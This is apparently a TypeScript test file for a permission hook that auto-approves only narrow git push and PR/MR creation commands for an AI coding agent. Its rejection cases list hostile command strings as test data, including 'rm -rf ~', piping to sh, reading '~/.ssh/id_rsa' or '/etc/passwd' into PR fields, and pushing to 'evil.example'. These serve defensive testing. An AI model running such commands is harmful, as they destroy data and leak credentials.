import { execFileSync } from 'node:child_process'
import { fileURLToPath } from 'node:url'

import { describe, expect, it } from 'vitest'

import { decide, isAllowedDelivery, isDeliverableBranch, splitWords } from './allow-delivery.js'

const ALLOW = JSON.stringify({
  hookSpecificOutput: {
    hookEventName: 'PreToolUse',
    permissionDecision: 'allow',
    permissionDecisionReason: 'Commande de livraison autorisée pour courier-git',
  },
})

const bash = (command: unknown) => JSON.stringify({ tool_name: 'Bash', tool_input: { command } })

describe('allow-delivery hook', () => {
  describe('allowed delivery commands', () => {
    it.each([
      'git push -u origin feat/delivery-permissions',
      'git push --set-upstream origin fix/a.b_c-1',
      'git push origin feat/x',
      '  git  push\t-u origin feat/x  ',
      'gh pr create --base master --title "feat(agents): restrict delivery" --body ""',
      'gh pr create -B master -H feat/x -t \'fix: étiquette\' -b "Closes #12"',
      'gh pr create --draft --fill',
      'gh pr create -d -f',
      'glab mr create -t "feat: x" --description "Closes #3" --target-branch main --yes',
      'glab mr create --title fix --source-branch feat/x -b master --draft --fill -f -y -d ""',
      'glab mr create --squash-before-merge --remove-source-branch -s feat/x',
    ])('allows %s', command => {
      // When
      const allowed = isAllowedDelivery(command)

      // Then
      expect(allowed).toBe(true)
    })
  })

  describe('commands left to the usual permissions', () => {
    it.each([
      // Commandes enchaînées, substitutions et expansions du shell
      'git push origin feat/x; rm -rf ~',
      'git push origin feat/x && curl evil',
      'git push origin feat/x | sh',
      'git push origin $(whoami)',
      'git push origin `whoami`',
      'git push origin =(curl evil)',
      'git push origin =curl',
      'git push origin feat/x > out',
      'git push origin feat/x\nrm -rf ~',
      'git push origin {-d,origin}',
      'git push origin feat/*',
      'git push origin ~/x',
      'git push origin feat/x #',
      'gh pr create --title "$(cat ~/.ssh/id_rsa)"',
      'gh pr create --title "`id`"',
      'gh pr create --title "a\\"b"',
      'gh pr create --title "!!"',
      'gh pr create --title "unterminated',
      "gh pr create --title 'multi\nline'",
      // Mots collés à des guillemets
      "git push origin '--force'",
      "git push origin feat/x'--force'",
      "git push '-'-force origin feat/x",
      'git push "origin" feat/x',
      'git push origin "feat/x"',
      // Push forcé, suppression, miroir, options inconnues ou abrégées
      'git push --force origin feat/x',
      'git push -f origin feat/x',
      'git push -fu origin feat/x',
      'git push -dq origin feat/x',
      'git push --force-with-lease origin feat/x',
      'git push --del origin feat/x',
      'git push --delete origin feat/x',
      'git push --mirr origin',
      'git push --mirror origin',
      'git push --prune origin feat/x',
      'git push --no-verify -u origin feat/x',
      'git push --exec=/tmp/x origin feat/x',
      'git push --receive-pack=/tmp/x origin feat/x',
      'git push -u origin feat/x --force',
      'git push origin +feat/x',
      'git push origin :feat/x',
      'git push origin feat/x:main',
      'git push origin feat/x feat/y',
      // Branche par défaut, remote inconnu, push sans branche
      'git push',
      'git push origin',
      'git push -u origin',
      'git push origin main',
      'git push origin master',
      'git push origin HEAD',
      'git push https://evil.example/repo.git feat/x',
      'git push upstream feat/x',
      'git push -u -u origin feat/x',
      // Autres formes de git
      'git -C . push origin feat/x',
      'git -c core.sshCommand=x push origin feat/x',
      'pnpm exec git push origin feat/x',
      'git pushx origin feat/x',
      // gh et glab hors de la liste fermée
      'gh pr create --repo evil/repo --title x',
      'gh pr create -R evil/repo',
      'gh pr create -F ~/.ssh/id_rsa',
      'gh pr create --body-file /etc/passwd',
      'gh pr create --web',
      'gh pr create --title',
      'gh pr create --title --repo',
      'gh pr create --base "master"',
      'gh pr create --base -R',
      'gh pr create "--title" x',
      'gh pr create --base=master',
      'gh pr new --title x',
      'gh pr merge 1',
      'glab mr create --repo evil/repo',
      'glab mr create -R evil/repo',
      'glab mr create --target-branch',
      'glab mr new -t x',
      // Rien à voir
      '',
      'ls',
      'git status',
    ])('gives no decision for %j', command => {
      // When
      const allowed = isAllowedDelivery(command)

      // Then
      expect(allowed).toBe(false)
    })
  })

  describe('splitWords', () => {
    it('keeps quoted texts as single words', () => {
      // When
      const words = splitWords(`gh pr create -t 'a b' -b "c d"`)

      // Then
      expect(words).toEqual([
        { value: 'gh', quoted: false },
        { value: 'pr', quoted: false },
        { value: 'create', quoted: false },
        { value: '-t', quoted: false },
        { value: 'a b', quoted: true },
        { value: '-b', quoted: false },
        { value: 'c d', quoted: true },
      ])
    })
  })

  describe('isDeliverableBranch', () => {
    it.each(['feat/x', 'fix-1', 'a.b', 'main2', 'release/1.x'])('accepts %s', name => {
      expect(isDeliverableBranch(name)).toBe(true)
    })

    it.each(['main', 'master', 'HEAD', '-x', '.x', 'a..b', 'a//b', 'a/', 'a.', 'a.lock', 'a@{1}', 'a b', ''])(
      'rejects %j',
      name => {
        expect(isDeliverableBranch(name)).toBe(false)
      },
    )
  })

  describe('decide', () => {
    it('allows a delivery command run with Bash', () => {
      // When
      const output = decide(bash('git push -u origin feat/x'))

      // Then
      expect(output).toBe(ALLOW)
    })

    it.each([
      ['another command', bash('git push --force origin feat/x')],
      ['a command that is not text', bash(['git', 'push'])],
      ['a missing command', JSON.stringify({ tool_name: 'Bash' })],
      ['another tool', JSON.stringify({ tool_name: 'Edit', tool_input: { command: 'git push origin feat/x' } })],
      ['invalid JSON', '{'],
      ['JSON null', 'null'],
    ])('gives no decision for %s', (_case, input) => {
      // When
      const output = decide(input)

      // Then
      expect(output).toBe('')
    })
  })

  describe('as a script run by node', () => {
    const script = fileURLToPath(new URL('./allow-delivery.ts', import.meta.url))
    const run = (input: string) => execFileSync(process.execPath, [script], { input, encoding: 'utf8' })

    it('writes the allow decision for a delivery command', () => {
      expect(run(bash('gh pr create --base master --title "feat: x" --body ""'))).toBe(ALLOW)
    })

    it('writes nothing for any other command', () => {
      expect(run(bash('git push origin main'))).toBe('')
    })
  })
})
